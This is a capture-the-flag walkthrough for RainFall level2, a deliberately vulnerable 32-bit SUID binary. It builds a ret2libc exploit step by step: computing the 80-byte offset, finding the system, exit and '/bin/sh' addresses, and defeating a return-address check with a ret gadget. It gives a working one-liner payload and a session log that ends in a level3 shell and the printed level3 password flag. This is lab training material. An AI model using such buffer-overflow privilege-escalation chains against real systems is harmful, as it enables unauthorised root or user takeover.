# level2

---

```text
RainFall – level2 exploit walkthrough

Binary summary
- 32-bit ELF, SUID level3 (owner).
- Vulnerable function `p`:
  - Uses `gets` on a 76-byte stack buffer.
  - Then checks the (original) saved return address:
    - `ret = *(ebp+4);`
    - `if ((ret & 0xb0000000) == 0xb0000000) { printf("(%p)\n", ret); _exit(1); }`
  - Prints the buffer and calls `strdup`.
- `main` just calls `p`.

Goal
- Use a ret2libc chain (no shellcode on stack) to execute `system("/bin/sh")` and get a shell as level3.

1. Confirm the overflow and compute offset
- In gdb:
  - `gdb ./level2`
  - `run < <(python -c 'print "A"*100')`
  - You should see `EIP = 0x41414141` → overflow confirmed.
- Disassemble `p` to get the buffer size:
  - `disas p`
  - Look for an instruction like:

    ```text
    lea -0x4c(%ebp), %eax
    ```

    The `0x4c` here is the buffer size in hex (76 bytes), so the layout on the stack is:

    - 76 bytes: `buf`
    - 4 bytes: saved EBP
    - 4 bytes: saved RET

    which means the offset from the start of `buf` to the saved RET is `76 + 4 = 80` bytes.

2. Find libc addresses in gdb
- Set breakpoint and run:
  - `b main`
  - `run`
- Get `system` address:
  - `p system`
  - On RainFall this gave: `system = 0xb7e6b060`
- Get `exit` address:
  - `p exit`
  - On RainFall this gave: `exit = 0xb7e5ebe0`
- Get libc mapping:
  - `info proc map`
  - Note the libc range, e.g.: `0xb7e2c000-0xb7fcf000 /lib/i386-linux-gnu/libc-2.15.so`
- Search that range for `"/bin/sh"`:
  - `find 0xb7e2c000, 0xb7fcf000, "/bin/sh"`
  - On RainFall this returned: `0xb7f8cc58`
- Summary of addresses used:
  - `SYSTEM = 0xb7e6b060`
  - `EXIT   = 0xb7e5ebe0`
  - `BINSH  = 0xb7f8cc58`

These addresses are **examples** from the RainFall environment. On your system you must re-run `p system`, `p exit`, and the `find ... "/bin/sh"` command and substitute the addresses you actually get.

3. Avoid the stack check with a ret gadget
- The check rejects saved RET if its high bits are `0xb...`.
- We cannot put a `0xb...` address as the first return target.
- Use a `ret` gadget inside the binary (0x0804...) as the first RET:
  - From `disas p`:
    - `0x0804853d: leave`
    - `0x0804853e: ret`
  - Use `RETGAD = 0x0804853e` as the first RET.

4. Final stack layout for ret2libc
- Buffer (76 bytes) → padding.
- Saved EBP (4 bytes) → overwritten by padding.
- Saved RET (first RET target) = `RETGAD`.
- Next words on the stack (used by second ret/`system`):
  - `SYSTEM`
  - `EXIT`
  - `BINSH`
- Execution flow:
  - Original RET (0x0804853e) passes the `(ret & 0xb0000000)` check.
  - `p` executes `leave; ret` → jumps to `0x0804853e`.
  - `0x0804853e` executes `ret` again → pops `SYSTEM` and jumps to it.
  - `system` sees:
    - return address = `EXIT`
    - first argument = `BINSH`
  - `system("/bin/sh")` runs as level3.

5. Exploit command (with interactive shell)
- Run this as `level2`, **outside gdb**:

  (python -c 'import struct;RETGAD=0x0804853e;SYSTEM=0xb7e6b060;EXIT=0xb7e5ebe0;BINSH=0xb7f8cc58;payload="A"*80;payload+=struct.pack("<I",RETGAD);payload+=struct.pack("<I",SYSTEM);payload+=struct.pack("<I",EXIT);payload+=struct.pack("<I",BINSH);print payload'; cat) | ./level2

- Explanation:
  - `python -c '...'` prints the crafted payload.
  - `cat` keeps stdin open so the spawned `/bin/sh` stays interactive.
  - The whole pipeline feeds the payload to `./level2`.

In this one-liner:

- `"A"*80` builds the padding to reach the saved return address.
- Each `struct.pack("<I", ...)` appends a 4‑byte little‑endian address to the payload in order: first `RETGAD`, then `SYSTEM`, then `EXIT`, then `BINSH`.

6. Post-exploit steps
- In the spawned shell:
  - `id`
  - `whoami`   → should show `level3` (or euid=level3).
- Get the level3 password:
  - `cat /home/user/level3/.pass`

level2@RainFall:~$ (python -c 'import struct;RETGAD=0x0804853e;SYSTEM=0xb7e6b060;EXIT=0xb7e5ebe0;BINSH=0xb7f8cc58;payload="A"*80;payload+=struct.pack("<I",RETGAD);payload+=struct.pack("<I",SYSTEM);payload+=struct.pack("<I",EXIT);payload+=struct.pack("<I",BINSH);print payload'; cat) | ./level2
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA>AAAAAAAAAAAA>`?????X???
whoami
level3
getflag
/bin/sh: 2: getflag: not found
cat /home/user/level3/.pass                            
492deb0e7d14c4b5695173cca843c4384fe52d0857c2b0718e1a521a4d33ec02
```
